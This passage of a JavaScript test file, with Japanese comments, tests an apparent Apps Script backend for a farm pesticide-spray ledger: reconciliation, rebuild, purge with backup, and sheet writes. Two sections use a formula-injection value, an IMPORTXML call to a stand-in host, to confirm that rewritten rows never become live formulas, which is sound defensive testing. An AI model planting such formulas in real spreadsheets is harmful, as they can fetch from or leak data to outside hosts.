  sh.getRange(2, 11).setValue(new Date(Date.now() - lag - 60000).toISOString());
  const old = post(ctx, { type: "pull", team: TEAM, since: r.serverTime });
  eq("幅より古い行は配り直さない", old.fields.length, 0);
}

// ── 20. 台帳を作業シートから作れるか(提案D・第2段) ──────────
// 「防除記録」シートの列は全部「作業」シートにもある。最後に残っていた
// 実績メモも v9.04 で足した。ここでは、pushWorks(→ledgerSyncWorks_)だけで
// 台帳が書かれ、作業シートから作り直した台帳が今の台帳と一致することを
// 確かめる。record / report は Task3 で実際に消した(この一致の実測が
// その根拠になった)。
{
  const ctx = makeContext({});
  const CHEMS = [{ name: "薬剤A", useName: "殺菌剤", formName: "フロアブル", ratio: 1000, ml: 100 }];
  const CHEM_TEXT = "薬剤A(殺菌剤・フロアブル・1000倍・100mL)";
  const ID = 9101;
  const W = {
    id: ID, workDate: "2026-08-20", fieldId: 3, fieldName: "北の田",
    status: "done", plannedL: 100, sprayedL: 95, reportAreaA: 12.5,
    chemCount: 1, chemText: CHEM_TEXT, crop: "水稲", areaA: 12.5,
    chems: CHEMS, totalL: 100, waterMl: 99900, memo: "予定のメモ",
    reportMemo: "実際は少なめ", seq: 0, by: "藤本", deviceId: "d1",
    reportedAt: "2026-08-20T04:00:00.000Z",
    updatedAt: "2026-08-20T04:00:00.000Z",
  };
  post(ctx, { type: "pushWorks", team: TEAM, items: [W] });
  // 実績メモが往復すること(この列が無いと台帳の備考が作れない)
  eq("実績メモが戻る",
     post(ctx, { type: "pull", team: TEAM, since: "" }).works[0].reportMemo, "実際は少なめ");

  // 照合は読むだけ。ボタンの案内にもそう書いてあるので、機械で確かめる(v9.09)。
  // 文言だけを検査しても、実際に書かないことの保証にはならない
  const lgSheet = ctx.SHEET_STATE.getSheetByName("防除記録");
  const wkSheet = ctx.SHEET_STATE.getSheetByName("作業");
  lgSheet._writeCells = 0;
  wkSheet._writeCells = 0;
  const c = post(ctx, { type: "ledgerCheck", team: TEAM });
  eq("照合は1セルも書かない", [lgSheet._writeCells, wkSheet._writeCells], [0, 0]);
  eq("作業シートから作った台帳が今の台帳と一致する",
     [c.ok, c.same, c.differ, c.onlyWork, c.onlyLedger, c.sample],
     [true, 1, 0, 0, 0, []]);

  // 台帳を手で書き換えたら気づくこと(気づかないなら照合の意味がない)
  const lg = ctx.SHEET_STATE.getSheetByName("防除記録");
  lg.getRange(2, 12).setValue(999);            // 実散布量
  const c2 = post(ctx, { type: "ledgerCheck", team: TEAM });
  eq("違いがあれば拾う", [c2.same, c2.differ], [0, 1]);
  eq("どの列が違うかまで出す",
     [c2.sample[0].why, c2.sample[0].made, c2.sample[0].ledger],
     ["実散布量(L)", "95", "999"]);
  // 件数だけでは直しようがない。列ごとに数える(v9.06)
  eq("列ごとの件数", c2.byCol, { "実散布量(L)": 1 });
  // 1行に2列以上の違いがあっても、全部数えること(v9.09)。
  // 最初の1列で打ち切ると、記録者が違う行では状態や実散布量が
  // いくつ違っても集計に出ない。この数値を読んで本番実行の可否を
  // 決めるので、下限しか出ないのでは判断できない
  lg.getRange(2, 4).setValue("別の人");   // 記録者も違わせる
  {
    const c = post(ctx, { type: "ledgerCheck", team: TEAM });
    eq("2列違えば 2列とも数える", c.byCol, { "記録者": 1, "実散布量(L)": 1 });
    eq("見本は最初の1列だけ", c.sample[0].why, "記録者");
    eq("行数としては1件", c.differ, 1);
  }
  lg.getRange(2, 4).setValue("藤本");
  // 最初の1件は全列を並べる。どこが合っているかも見たい
  eq("1件目の全列を返す", c2.pair.id, "9101");
  {
    const c = c2.pair.cols.filter(x => !x.same);
    eq("違うのは実散布量だけ",
       [c.length, c[0].col, c[0].made, c[0].ledger], [1, "実散布量(L)", "95", "999"]);
    // 受信日時は比べない(台帳と作業で必ずずれる)ので、並べる列にも入れない
    eq("受信日時は並べない",
       c2.pair.cols.some(x => x.col === "受信日時"), false);
  }
  lg.getRange(2, 12).setValue(95);

  // 台帳にだけある行(古い版で入れた記録など)は「作業シートに無い」と出す
  lg.appendRow(["", "9999", "2026-08-01", "藤本", "昔の田", "", "", 0, "", 0, 0, "", "調合済", "", "", TEAM]);
  const c3 = post(ctx, { type: "ledgerCheck", team: TEAM });
  eq("台帳にだけある行は数える", [c3.same, c3.onlyLedger], [1, 1]);
  eq("その行の理由", c3.sample[0].why, "作業シートに無い");
  // 記録IDが重なる行を数える(v9.09)。照合と作り直しで見ている行が違うと、
  // 直したのに照合が0にならない
  eq("重なりは無い", c3.dup, 0);
  // 既にある記録ID と同じIDの行を、中身を違えて足す。
  // 先勝ちなら元の行を見るので一致、後勝ちならこの偽の行を
  // 見るので食い違いになる。作り直しは先勝ちなので、
  // 照合を後勝ちにしてしまうと「直したのに照合が0にならない」
  lg.appendRow(["", "9101", "2026-08-20", "別の人", "偽の行", "", "", 0, "", 0, 0, "", "調合済", "", "", TEAM]);
  {
    const c = post(ctx, { type: "ledgerCheck", team: TEAM });
    eq("重なっていれば数える", c.dup, 1);
    // 先勝ち。作り直し(ledgerRebuild_)と揃えてある
    eq("先に見つけた行を採る(偽の行を見ない)", c.differ, 0);
  }
  // 偽の二重行を空にして片づける(以降の件数に響かせない)
  lg.getRange(lg.getLastRow(), 1, 1, 16).setValues([new Array(16).fill("")]);

  // 実績を取り消したら、作り直した台帳も「調合済」に戻ること。
  // 取り消しの送信(unreport)は Task3 で消した。今は作業を mixed(未報告)に
  // 戻して pushWorks するだけで、台帳側もその内容に揃う
  post(ctx, { type: "pushWorks", team: TEAM, items: [Object.assign({}, W, {
    status: "mixed", sprayedL: 0, reportAreaA: "", reportedAt: "",
    updatedAt: "2026-08-20T05:00:00.000Z" })] });
  const c4 = post(ctx, { type: "ledgerCheck", team: TEAM });
  eq("取り消し後も pushWorks だけで台帳が揃うので食い違わない",
     c4.differ, 0);
  // 9999 の行は作業シートに無いまま
  eq("残っているのは台帳だけの行", c4.onlyLedger, 1);
  // 状態と報告日と実散布量はちゃんと戻っている
  eq("状態は調合済に戻る", lg.getRange(2, 13).getValue(), "調合済");
  // 備考も作業シートの「予定のメモ」に上書きされている(実績メモは残らない)
  eq("備考も予定のメモに戻る", lg.getRange(2, 15).getValue(), "予定のメモ");

  eq("ledgerCheck は team 必須",
     post(ctx, { type: "ledgerCheck" }).error, "team required");
  eq("features に載っている",
     (JSON.parse(ctx.doGet().getContent()).features || []).indexOf("ledgerCheck") >= 0, true);
}

// ── 21. 知らない種類は「unknown type」で返す(v9.05・Task3で拡張) ──────
// v9.04 までは、知らない種類が record の中身の検査に落ちて
// 「invalid payload」になっていた。アプリ側は unknown type を
// 「動いているGASが古い」の目印にしているので、古いのに古いと分からず、
// 「送ったものが壊れている」と読める案内が出た。
// 実際に v9.04 の ledgerCheck を古いGASに送ってそうなった。
//
// Task3 で record/report/unreport/pushRecords の分岐そのものを消した。
// 消したあとは、この4種類も「知らない種類」と同じ扱いになり unknown type が
// 返る。まだ更新していない古いアプリがこれを送ると「GASが古い」と誤読する
// 案内が出るが、更新(アプリの側)が正しい対処であることに変わりはないので、
// これは受け入れる(ブリーフの裁定)。
{
  const ctx = makeContext({});
  eq("知らない種類は unknown type",
     post(ctx, { type: "なんだこれ", team: TEAM }).error, "unknown type");
  // 中身が付いていても同じ。種類の判定が先
  eq("中身があっても種類が先",
     post(ctx, { type: "なんだこれ", team: TEAM,
                 record: { id: 1, chems: [] } }).error, "unknown type");
  // 消した4種類も、中身の有無にかかわらず unknown type になる
  // (invalid payload には落ちない。種類の判定が中身の検査より先)
  eq("record も unknown type",
     post(ctx, { type: "record", team: TEAM, record: { id: 1, chems: [] } }).error, "unknown type");
  eq("report も unknown type",
     post(ctx, { type: "report", team: TEAM, record: { id: 1 } }).error, "unknown type");
  eq("unreport も unknown type",
     post(ctx, { type: "unreport", team: TEAM, record: { id: 1 } }).error, "unknown type");
  eq("pushRecords も unknown type",
     post(ctx, { type: "pushRecords", team: TEAM, items: [] }).error, "unknown type");
  // 中身が無くても同じ(invalid payload に落ちない)
  eq("record は中身が無くても unknown type",
     post(ctx, { type: "record", team: TEAM }).error, "unknown type");
}

// ── 22. 台帳を作業シートから作り直す(提案D・第3段) ──────────
// 追記と更新だけ。行は消さない。受信日時は書き換えない。
{
  const ctx = makeContext({});
  const mk = (id, day, done, by, name) => ({
    id: id, workDate: day, fieldId: 1, fieldName: name,
    // 台帳に載るのは実績の入った行だけ(v9.28)。ここは作り直しの足す/直すを
    // 見る検査なので、3件とも実績のある作業で作る(未実施だと台帳に行が
    // できず、足す/直すを観察できない)
    status: "done", plannedL: 10,
    sprayedL: done ? 33 : 21, reportAreaA: 12,
    chemCount: 1, chemText: "薬剤A(1000倍)", crop: "水稲", areaA: 12,
    chems: [{ name: "薬剤A", ratio: 1000 }],
    totalL: 10, waterMl: 0, memo: "", reportMemo: "", seq: 0,
    by: by, deviceId: "d1",
    reportedAt: done ? day + "T04:00:00.000Z" : "",
    updatedAt: day + "T04:00:00.000Z",
  });
  post(ctx, { type: "pushWorks", team: TEAM, items: [
    mk(101, "2026-08-20", true, "田中", "北の田"),
    mk(102, "2026-08-20", false, "藤本", "南の田"),
    mk(103, "2026-08-21", true, "田中", "東の田"),
  ]});
  const lg = ctx.SHEET_STATE.getSheetByName("防除記録");
  // v9.13 から pushWorks が台帳も書くので、この時点で3行とも台帳に揃っている
  // (record を送らなくても揃うことは §24 で検査済み)。
  // ledgerRebuild_ の「足す/直す」を検査するには、台帳がまだ古いままの
  // 状態を作る必要がある。record 経由(既存行があると薬剤欄しか
  // 上書きしない)ではもう再現できないので、台帳シートを直接いじって、
  // 実データで見つかった食い違い(記録者が送った端末の名前になっている・
  // 報告前のまま)と、まだ一度も反映されていない行を再現する
  lg.getRange(2, 4).setValue("藤本");    // 記録者を間違える(実データで75件出た形)
  lg.getRange(2, 12).setValue("");       // 実績はまだ入っていない体にする
  lg.getRange(2, 13).setValue("調合済");
  lg.getRange(2, 14).setValue("");
  lg.getRange(3, 1, 2, 16).setValues([   // 102・103 はまだ台帳に無い体にする
    new Array(16).fill(""), new Array(16).fill("") ]);
  const before = lg.getRange(2, 1).getValue();   // 受信日時
  eq("台帳の記録者は送った端末の名前になっている", lg.getRange(2, 4).getValue(), "藤本");

  // ── 下見(1セルも書かない) ──
  // 「書かないつもり」では足りない。台帳は元帳なので、書いたセル数を数える
  lg._writeCells = 0;
  const wk = ctx.SHEET_STATE.getSheetByName("作業");
  wk._writeCells = 0;
  const dry = post(ctx, { type: "ledgerRebuild", team: TEAM, dryRun: true });
  eq("下見は1セルも書かない", [lg._writeCells, wk._writeCells], [0, 0]);
  eq("下見の結果", [dry.ok, dry.dryRun, dry.added, dry.updated, dry.untouched], [true, true, 2, 1, 0]);
  // 「足す 2 件」の中身が分かること(v9.09)。実施済なのか予定のままなのかで、
  // 元帳に入れてよいかの判断が変わる
  // v9.28 から台帳に載るのは実績のある行だけなので、内訳も散布済に寄る
  eq("足す行の内訳", dry.addedBy, { "散布済・薬剤あり": 2 });
  eq("直る列が分かる", dry.cols.map(c => c.col).sort(),
     ["記録者", "実散布量(L)", "報告日", "状態"].sort());
  eq("下見では行が増えていない", lg.getLastRow(), 2);
  eq("下見では記録者も変わっていない", lg.getRange(2, 4).getValue(), "藤本");

  // ── 本番 ──
  const run = post(ctx, { type: "ledgerRebuild", team: TEAM });
  eq("作り直しの結果", [run.ok, run.dryRun, run.added, run.updated], [true, false, 2, 1]);
  eq("行が増えた", lg.getLastRow(), 4);
  eq("記録者が実施した人に直る", lg.getRange(2, 4).getValue(), "田中");
  eq("状態が散布済に直る", lg.getRange(2, 13).getValue(), "散布済");
  eq("実散布量が入る", lg.getRange(2, 12).getValue(), 33);
  eq("受信日時は書き換えない", lg.getRange(2, 1).getValue(), before);
  // 足した行の受信日時は、既存行と同じ書式・同じ時刻帯にする(v9.09)。
  // ISO のままだと、足した行だけ見た目が違う。台帳は人が読んで印刷する表
  {
    const stamp = String(lg.getRange(lg.getLastRow(), 1).getValue());
    eq("足した行の受信日時は JST の日時の形",
       /^\d{4}-\d{2}-\d{2} \d{2}:\d{2}:\d{2}$/.test(stamp), true);
    eq("既存行と同じ形", /^\d{4}-\d{2}-\d{2} \d{2}:\d{2}:\d{2}$/.test(String(before)), true);
  }

  // ── もう一度やっても何も動かない ──
  const again = post(ctx, { type: "ledgerRebuild", team: TEAM });
  eq("2回目は何も変わらない", [again.added, again.updated, again.untouched], [0, 0, 3]);
  eq("行数も変わらない", lg.getLastRow(), 4);

  // ── 照合が通る ──
  const c = post(ctx, { type: "ledgerCheck", team: TEAM });
  eq("作り直したあとは食い違いが無い", [c.same, c.differ, c.onlyWork, c.onlyLedger], [3, 0, 0, 0]);

  // ── 台帳にしか無い行は消さない ──
  lg.appendRow(["", "9999", "2026-08-01", "藤本", "昔の田", "", "", 0, "", 0, 0, "", "調合済", "", "", TEAM]);
  const keep = post(ctx, { type: "ledgerRebuild", team: TEAM });
  eq("台帳にしか無い行は数えるだけ", keep.kept, 1);
  eq("消していない", lg.getLastRow(), 5);
  eq("中身もそのまま", lg.getRange(5, 5).getValue(), "昔の田");

  // ── 削除済みの作業は台帳に足さない ──
  post(ctx, { type: "pushWorks", team: TEAM, items: [Object.assign(mk(104, "2026-08-22", true, "田中", "消した田"),
    { deleted: true, updatedAt: "2026-08-22T05:00:00.000Z" })] });
  const del = post(ctx, { type: "ledgerRebuild", team: TEAM });
  eq("削除済みは足さない", del.added, 0);

  // ── 別のチームの作業は混ぜない ──
  const beforeNct = lg.getLastRow();
  post(ctx, { type: "pushWorks", team: "NCT", items: [mk(201, "2026-08-20", true, "前川", "他所の田")] });
  const other = post(ctx, { type: "ledgerRebuild", team: TEAM });
  eq("別チームは足さない", other.added, 0);
  // v9.13 から pushWorks も台帳を書くので、この時点で NCT の行は
  // もう台帳にある。ledgerRebuild_ 単体でも「そのチームの足りない行」を
  // 見つけられることを確かめるため、pushWorks が足した分をいったん消す
  eq("pushWorks だけで NCT の行が増える(前提の確認)", lg.getLastRow(), beforeNct + 1);
  lg.deleteRows(beforeNct + 1, 1);
  const nct = post(ctx, { type: "ledgerRebuild", team: "NCT", dryRun: true });
  eq("そのチームで呼べば足りない行が見える", nct.added, 1);

  // ── シートの行数を超えても落ちない ──
  // 実データでは 254 行足す見込み。行を確保せずに書くと途中で止まる
  {
    const many = [];
    for (let i = 0; i < 300; i++) many.push(mk(30000 + i, "2026-08-25", i % 2 === 0, "田中", "圓" + i));
    const baseRow = lg.getLastRow();
    post(ctx, { type: "pushWorks", team: TEAM, items: many.slice(0, 150) });
    post(ctx, { type: "pushWorks", team: TEAM, items: many.slice(150) });
    // v9.13 から pushWorks も台帳を書くので、この時点でもう300行とも
    // 台帳にある。ledgerRebuild_ 単体で300行を確保しながら足せることを
    // 検査するため、pushWorks が足した分をいったん台帳から消して、
    // まだ反映されていない体に戻す
    eq("pushWorks だけで300行増える(前提の確認)", lg.getLastRow(), baseRow + 300);
    lg.deleteRows(baseRow + 1, 300);
    // シートの行数を実物より狭くして、確保を忘れたら落ちることを見る
    lg.maxRows = baseRow + 10;
    const big = post(ctx, { type: "ledgerRebuild", team: TEAM });
    eq("300行足せる", big.added, 300);
    eq("行が入っている", lg.getLastRow(), baseRow + 300);
    const c2 = post(ctx, { type: "ledgerCheck", team: TEAM });
    eq("足したあとも食い違わない", c2.differ, 0);
  }

  // ── 読んで書き戻すとき、数式インジェクションの防御を外さない ──
  // 先頭のアポストロフィは getValues では戻らないので、素のまま
  // setValues すると、Sheets が生きた数式として再解釈する。
  // 台帳は全チームの行を含むので、1回の作り直しで全行ぶん
  // 一斉に再点火しうる。直さない列・直さない行・別チームの行が危ない。
  {
    // 別チームの行に、数式になりうる圃場名を入れておく。
    // record は Task3 で消したので、pushWorks(→ledgerSyncWorks_)で
    // 直接台帳へ書かせる(これも自動で台帳を書く経路なので、record より
    // むしろ素直に再現できる)
    post(ctx, { type: "pushWorks", team: "NCT",
                items: [mk(8801, "2026-08-20", false, "前川", '=IMPORTXML("http://x","//y")')] });
    const row = lg.getLastRow();
    eq("入れた時点では数式ではない", lg._isFormulaAt(row, 5), false);
    // 別チーム(TEAM)で作り直す。この行は触らないはず。
    // 書き戻しが実際に走るよう、足りない行を1件作っておく
    // (変化が無いと setValues 自体を呼ばないので、検査にならない)。
    // v9.13 から pushWorks も台帳を書くので、いったん足してから
    // 台帳側だけ消し、ledgerRebuild_ に足させる
    post(ctx, { type: "pushWorks", team: TEAM,
                items: [mk(8802, "2026-08-23", true, "田中", "新しい田")] });
    lg.deleteRows(lg.getLastRow(), 1);
    const r8802 = post(ctx, { type: "ledgerRebuild", team: TEAM });
    eq("書き戻しが実際に走っている", r8802.added, 1);
    eq("書き戻しても数式にならない", lg._isFormulaAt(row, 5), false);
    eq("中身も変わらない",
       lg.getRange(row, 5).getValue(), '=IMPORTXML("http://x","//y")');
  }

  eq("ledgerRebuild は team 必須",
     post(ctx, { type: "ledgerRebuild" }).error, "team required");
  eq("features に載っている",
     (JSON.parse(ctx.doGet().getContent()).features || []).indexOf("ledgerRebuild") >= 0, true);
}

// ── 22b. 作り直しで余分な行を退避してから消す(v9.27) ──────────────
//
// 台帳は転記元にする1枚なので、作業シートにもう無い行(予定だけのまま
// 凍った行・統合で消えた圃場の行)が残っていると読み違える。実データでは
// 「台帳にしか無い」が657件あった。
// 自動では1行も消さない(S1)。消すのは purge を付けて手で押したときだけで、
// そのときは必ず先に丸ごと退避する(S2)。
{
  const ctx = makeContext({});
  const lg = () => ctx.SHEET_STATE.getSheetByName("防除記録");
  const mk = (fieldId, date, done, by, name) => ({
    id: date + "-" + fieldId, fieldId: fieldId, workDate: date,
    fieldName: name, status: done ? "done" : "mixed",
    plannedL: 10, sprayedL: done ? 9 : 0, reportAreaA: done ? 12 : "",
    chemCount: 1, chemText: "薬A(1000倍)", chems: [{ name: "薬A", ratio: 1000 }],
    totalL: 10, waterMl: 9000, by: by, deviceId: "dev-1",
    reportedAt: done ? date + "T02:00:00.000Z" : "",
    updatedAt: date + "T03:00:00.000Z", crop: "水稲", areaA: 12,
  });
  post(ctx, { type: "pushWorks", team: TEAM, items: [
    mk(301, "2026-09-07", true, "藤本", "北の田"),
    mk(302, "2026-09-07", true, "藤本", "南の田"),
  ] });
  const baseRows = lg().getLastRow();
  eq("前提: 実績2件が台帳にある", baseRows, 3);

  // 台帳にしか無い行を3種類足す。消してよいのはチーム一致の1件だけ
  lg().appendRow(["", "9999", "2026-09-06", "藤本", "凍った田", "", 12, 0, "", 0, 0, "", "調合済", "", "", TEAM]);
  lg().appendRow(["", "8888", "2026-09-06", "前川", "他所の田", "", 12, 0, "", 0, 0, "", "調合済", "", "", "NCT"]);
  lg().appendRow(["", "7777", "2026-09-06", "誰か", "古い田", "", 12, 0, "", 0, 0, "", "調合済", "", "", ""]);
  eq("前提: 余分な行を3件足した", lg().getLastRow(), baseRows + 3);

  // ── 下見は1行も消さない ──
  const dry = post(ctx, { type: "ledgerRebuild", team: TEAM, dryRun: true, purge: true });
  eq("下見で消せる件数が出る", dry.purgeable, 1);
  eq("下見は退避先の名前を教える", /^防除記録_旧_\d{8}_\d{4}/.test(String(dry.backupName || "")), true);
  eq("下見では消さない", lg().getLastRow(), baseRows + 3);
  eq("下見では退避シートも作らない",
     Object.keys(ctx.SHEET_STATE.sheets).filter(n => n.indexOf("防除記録_旧_") === 0).length, 0);

  // ── purge を付けなければ今までどおり触らない ──
  const noPurge = post(ctx, { type: "ledgerRebuild", team: TEAM });
  eq("purge 無しでは消さない(既定の振る舞いを変えない)", lg().getLastRow(), baseRows + 3);
  eq("purge 無しでも数は見せる", noPurge.kept, 3);

  // ── 退避に失敗したら1行も触らない ──
  ctx.SHEET_STATE.COPY_FAIL = true;
  const failed = post(ctx, { type: "ledgerRebuild", team: TEAM, purge: true });
  eq("退避に失敗したら中止する", [failed.ok, failed.error], [false, "backup"]);
  eq("失敗しても行は減らない", lg().getLastRow(), baseRows + 3);
  ctx.SHEET_STATE.COPY_FAIL = false;

  // ── 本番 ──
  const run = post(ctx, { type: "ledgerRebuild", team: TEAM, purge: true });
  eq("消した件数を返す", run.purged, 1);
  eq("チーム一致の余分な行だけ消えた", lg().getLastRow(), baseRows + 2);
  const names = lg().getRange(2, 5, lg().getLastRow() - 1, 1).getValues().map(r => r[0]);
  eq("凍った田は消えた", names.indexOf("凍った田"), -1);
  eq("他チームの行は残る", names.indexOf("他所の田") >= 0, true);
  eq("チーム欄が空の古い行は残る", names.indexOf("古い田") >= 0, true);
  eq("実績の行は残る", [names.indexOf("北の田") >= 0, names.indexOf("南の田") >= 0], [true, true]);

  // ── 退避シートが残っている ──
  {
    const backups = Object.keys(ctx.SHEET_STATE.sheets).filter(n => n.indexOf("防除記録_旧_") === 0);
    eq("退避シートが1枚できる", backups.length, 1);
    const b = backups.length ? ctx.SHEET_STATE.getSheetByName(backups[0]) : null;
    eq("退避シートは消す前の行数を持つ", b ? b.getLastRow() : null, baseRows + 3);
    const bn = b ? b.getRange(2, 5, Math.max(1, b.getLastRow() - 1), 1).getValues().map(r => r[0]) : [];
    eq("退避シートには消した行が残っている", bn.indexOf("凍った田") >= 0, true);
  }

  // ── 消したあとは照合が揃う ──
  // チーム一致の余分な行は消えたが、チーム欄が空の古い行は残す(S3)ので
  // 照合では1件として見え続ける。ここを0にするには、その行がどのチームの
  // ものかを人が決めて埋めるしかない
  const c = post(ctx, { type: "ledgerCheck", team: TEAM });
  eq("チーム一致の余分な行は照合から消える", c.onlyLedger, 1);
  eq("食い違いも無い", [c.same, c.differ, c.onlyWork], [2, 0, 0]);

  // ── 消すものが無ければ退避もしない ──
  const again = post(ctx, { type: "ledgerRebuild", team: TEAM, purge: true });
  eq("2回目は消すものが無い", again.purged, 0);
  eq("空振りでは退避シートを増やさない",
     Object.keys(ctx.SHEET_STATE.sheets).filter(n => n.indexOf("防除記録_旧_") === 0).length, 1);
}

// ── 23. 押し込み(upsertRows_)も、読んで書き戻している(v9.12) ──────
//
// upsertRows_ はシートを丸ごと読み、一部を差し替えて丸ごと書き戻す。
// 先頭のアポストロフィ(数式インジェクション対策)は getValues では戻らないので、
// 素のまま setValues すると Sheets が生きた数式として再解釈する。
//
// v9.09 で ledgerRebuild_ の同じ欠陥を直したが、こちらを見ていなかった。
// しかも ledgerRebuild_ は手で押したときだけ走るのに対し、こちらは
// 圃場・作業・薬剤の押し込みすべてが通る。端末は1.5秒の debounce で
// 自動送信するので、実質つねに走っている。
//
// 危ないのは「今回さわらない行」。同じ押し込みの中に1件でも変更があれば
// 全行が書かれる。
{
  const ctx = makeContext({});
  const EVIL = '=IMPORTXML("http://x","//y")';
  const mk = (id, date, fieldName) => ({
    id: id, workDate: date, fieldId: 3, fieldName: fieldName,
    status: "planned", plannedL: 100, sprayedL: 0, reportAreaA: "",
    chemCount: 0, chemText: "", crop: "水稲", areaA: 12.5,
    chems: [], totalL: 0, waterMl: 0, memo: "", reportMemo: "",
    seq: 0, by: "藤本", deviceId: "d1", reportedAt: "",
    updatedAt: "2026-08-20T04:00:00.000Z",
  });

  // ── 圃場マスタ ──
  post(ctx, { type: "pushFields", team: TEAM,
              items: [Object.assign({}, F1, { id: 2001, name: EVIL })] });
  const fs = ctx.SHEET_STATE.getSheetByName("圃場マスタ");
  eq("圃場名: 入れた時点では数式ではない", fs._isFormulaAt(2, 3), false);
  // 別の圃場を1件足す。2001 の行は触らないが、書き戻しには入る
  post(ctx, { type: "pushFields", team: TEAM,
              items: [Object.assign({}, F2, { id: 2002 })] });
  eq("圃場名: 触っていない行を書き戻しても数式にならない", fs._isFormulaAt(2, 3), false);
  eq("圃場名: 中身も変わらない", fs.getRange(2, 3).getValue(), EVIL);

  // ── 作業 ──
  post(ctx, { type: "pushWorks", team: TEAM,
              items: [mk(2101, "2026-08-20", EVIL)] });
  const ws = ctx.SHEET_STATE.getSheetByName("作業");
  eq("圃場名(作業): 入れた時点では数式ではない", ws._isFormulaAt(2, 5), false);
  post(ctx, { type: "pushWorks", team: TEAM,
              items: [mk(2102, "2026-08-21", "普通の田")] });
  eq("圃場名(作業): 触っていない行を書き戻しても数式にならない", ws._isFormulaAt(2, 5), false);
  eq("圃場名(作業): 中身も変わらない", ws.getRange(2, 5).getValue(), EVIL);

  // ── 薬剤マスタ ──
  post(ctx, { type: "pushChems", team: TEAM,
              items: [{ id: "c1", name: EVIL, use: "殺虫剤", form: "液剤",
                        updatedAt: "2026-08-01T00:00:00.000Z", by: "藤本", deviceId: "d" }] });
  const cs = ctx.SHEET_STATE.getSheetByName("薬剤マスタ");
  eq("薬剤名: 入れた時点では数式ではない", cs._isFormulaAt(2, 3), false);
  post(ctx, { type: "pushChems", team: TEAM,
              items: [{ id: "c2", name: "普通の薬", use: "殺菌剤", form: "水和剤",
                        updatedAt: "2026-08-01T00:00:00.000Z", by: "藤本", deviceId: "d" }] });
  eq("薬剤名: 触っていない行を書き戻しても数式にならない", cs._isFormulaAt(2, 3), false);
  eq("薬剤名: 中身も変わらない", cs.getRange(2, 3).getValue(), EVIL);

  // 別チームの行も同じ書き戻しに乗る。自分のチームの押し込みで再点火しないこと
  post(ctx, { type: "pushFields", team: "NCT",
              items: [Object.assign({}, F1, { id: 2003, name: EVIL })] });
  const nctRow = fs.getLastRow();
  post(ctx, { type: "pushFields", team: TEAM,
              items: [Object.assign({}, F1, { id: 2004, name: "別の田" })] });
  eq("別チームの行も数式にならない", fs._isFormulaAt(nctRow, 3), false);
}

// ── 24. pushWorks が台帳も書く(提案D・v9.13) ──────────
//
// 台帳(防除記録)は今まで record/report/unreport で別送りしていたが、
// ledgerCheck で実測して一致433・食い違い0だった(§20 参照)。
// pushWorks を受けた時点で台帳も書けば、端末は record/report を
// 送らなくても台帳が揃うはず、というのがここでの主張。
{
  const ctx = makeContext({});
  const mk = (id, day, done, by, name) => ({
    id: id, workDate: day, fieldId: 5, fieldName: name,
    // 予定だけ(薬剤も実績も無い)の作業は台帳に載せない規則(v9.25)。
    // ここは pushWorks が台帳を書くこと自体の検査なので、未実施側は調合済で作る
    status: done ? "done" : "mixed", plannedL: 20,
    sprayedL: done ? 18 : 0, reportAreaA: done ? 10 : "",
    chemCount: 1, chemText: "薬剤A(1000倍)", crop: "大豆", areaA: 10,
    chems: [{ name: "薬剤A", ratio: 1000 }],
    totalL: 20, waterMl: 0, memo: "予定メモ", reportMemo: done ? "実績メモ" : "",
    seq: 0, by: by, deviceId: "d1",
    reportedAt: done ? day + "T04:00:00.000Z" : "",
    updatedAt: day + "T04:00:00.000Z",
  });
  // 記録IDの列(COL.ID = 2)で台帳の行を探す。列の並びに依存しないようにする
  const findLgRow = (id) => {
    const last = lg.getLastRow();
    for (let r = 2; r <= last; r++) {
      if (String(lg.getRange(r, 2).getValue()) === String(id)) return r;
    }
    return -1;
  };

  // 1. pushWorks だけで台帳に行ができる(record を1度も送らない)
  const r1 = post(ctx, { type: "pushWorks", team: TEAM, items: [
    mk(9201, "2026-08-24", true, "田中", "西の田"),
  ]});
  // 台帳シートは pushWorks を受けて初めて作られる(record を送っていないため)
  const lg = ctx.SHEET_STATE.getSheetByName("防除記録");
  eq("pushWorks だけで台帳シートができる", !!lg, true);
  eq("pushWorks の応答に台帳の追加/更新件数が載る",
     [r1.ok, r1.ledgerAdded, r1.ledgerUpdated], [true, 1, 0]);
  eq("応答に行の中身(applied)を載せない", "applied" in r1, false);
  eq("台帳に1行できる(見出し込み2行)", lg.getLastRow(), 2);

  // 8. 実績あり(status: done)の作業で、台帳の状態が「散布済」・実散布量・
  //    報告日・実績メモが入る
  // 報告日はシート上では日付として解釈され Date で返る(台帳は人が読む表なので
  // ここは他の日付列と同じ扱い)。ymd_ で "yyyy-MM-dd" に戻してから比べる
  const ymd = v => ctx.read("ymd_")(v);
  const row9201 = findLgRow(9201);
  eq("状態が散布済になる", lg.getRange(row9201, 13).getValue(), "散布済");
  eq("実散布量が入る", lg.getRange(row9201, 12).getValue(), 18);
  eq("報告日が入る", ymd(lg.getRange(row9201, 14).getValue()), "2026-08-24");
  eq("実績メモが備考に入る", lg.getRange(row9201, 15).getValue(), "実績メモ");

  // 2. そのあと ledgerCheck の differ が 0、onlyWork が 0
  const c1 = post(ctx, { type: "ledgerCheck", team: TEAM });
  eq("record を送らなくても照合が一致する", [c1.differ, c1.onlyWork], [0, 0]);

  // S2 の検査。jstStamp_ は秒精度なので、1回目と2回目の pushWorks が
  // 同じ秒に走ると「値が変わらない」だけでは違反を見逃す(レビュー指摘・実測)。
  // 列1に判定用の番兵(あり得ない値)を直接入れておき、2回目の送信後も
  // その番兵が残っていることで「列1に一切書いていない」ことを確かめる
  const SENTINEL = "SENTINEL-S2";
  lg.getRange(row9201, 1).setValue(SENTINEL);

  // 3. 同じ作業をもう一度 pushWorks すると、台帳の行が増えない(更新になる)
  const r2 = post(ctx, { type: "pushWorks", team: TEAM, items: [
    Object.assign(mk(9201, "2026-08-24", true, "田中", "西の田"), {
      sprayedL: 19, updatedAt: "2026-08-24T05:00:00.000Z" }),
  ]});
  eq("2回目は更新になる(追加は0)", [r2.ledgerAdded, r2.ledgerUpdated], [0, 1]);
  eq("台帳の行数は増えない", lg.getLastRow(), 2);
  eq("実散布量は更新される", lg.getRange(row9201, 12).getValue(), 19);

  // 4. 更新のとき、台帳の受信日時(列1)は変わらない(S2)。
  // 番兵がそのまま残っていることで、列1に一切書いていないと分かる
  eq("受信日時は書き換えない(番兵が残る)", lg.getRange(row9201, 1).getValue(), SENTINEL);
  // 後始末。番兵を普通の受信日時の見た目に戻しておく(以降のテストに影響させない)
  lg.getRange(row9201, 1).setValue("2026-08-24 12:00:00");

  // 5. deleted: true の作業を送っても、台帳の行は消えない(S3)
